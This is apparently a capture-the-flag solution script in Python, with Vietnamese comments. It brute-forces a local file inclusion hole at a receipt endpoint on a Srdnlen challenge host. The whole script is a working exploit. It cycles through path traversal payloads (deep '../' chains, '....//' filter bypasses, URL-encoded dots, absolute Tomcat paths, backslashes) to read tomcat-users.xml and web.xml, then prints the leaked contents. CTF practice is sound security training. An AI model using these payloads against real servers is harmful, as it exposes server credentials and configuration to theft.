import requests

def brute_lfi():
    base_url = "http://doubleshop.challs.srdnlen.it"
    vulnerable_endpoint = "/api/receipt.jsp?id="
    
    # Danh sách các kỹ thuật bypass phổ biến
    payloads = [
        # 1. Đi sâu hơn (Deep traversal) - Thử 6 đến 10 cấp
        "../../../../../../conf/tomcat-users.xml",
        "../../../../../../../../conf/tomcat-users.xml",
        "../../../../../../../../../../conf/tomcat-users.xml",
        
        # 2. Kỹ thuật Bypass "Double" (Nếu hệ thống filter xóa chuỗi "../" 1 lần)
        "....//....//....//....//....//....//conf/tomcat-users.xml",
        "..././..././..././..././..././..././conf/tomcat-users.xml",
        
        # 3. URL Encoding 1 phần
        "%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/conf/tomcat-users.xml",
        
        # 4. Đường dẫn tuyệt đối (Absolute path) - Mặc định của Docker Tomcat
        "/usr/local/tomcat/conf/tomcat-users.xml",
        "/opt/tomcat/conf/tomcat-users.xml",
        
        # 5. Dùng backslash (Dành cho môi trường Windows nếu có)
        "..\\..\\..\\..\\..\\..\\conf\\tomcat-users.xml",
        
        # 6. Đọc file nội bộ ứng dụng (Để test xem LFI có thực sự tồn tại không)
        "../WEB-INF/web.xml"
    ]
    
    print("[*] Bắt đầu rải thảm (Fuzzing) các payload LFI...\n")
    
    for p in payloads:
        target_url = f"{base_url}{vulnerable_endpoint}{p}"
        print(f"[*] Đang thử: {p}")
        
        try:
            res = requests.get(target_url, timeout=5)
            
            # Kiểm tra xem có cấu hình user hoặc file xml gốc của web app không
            if res.status_code == 200 and ("manager-gui" in res.text or "<?xml" in res.text or "web-app" in res.text):
                print(f"\n[+] BINGO! Payload hoạt động: {p}")
                print("-" * 50)
                # In ra khoảng 1000 ký tự đầu để tránh trôi terminal
                print(res.text[:1000]) 
                print("-" * 50)
                print("\n[*] Script dừng lại vì đã khai thác thành công!")
                return
        except requests.exceptions.RequestException:
            print("    [-] Timeout hoặc lỗi kết nối, bỏ qua...")
            
    print("\n[-] Tất cả payload đều thất bại. Chúng ta cần đánh giá lại cách ứng dụng xử lý file!")

if __name__ == "__main__":
    brute_lfi()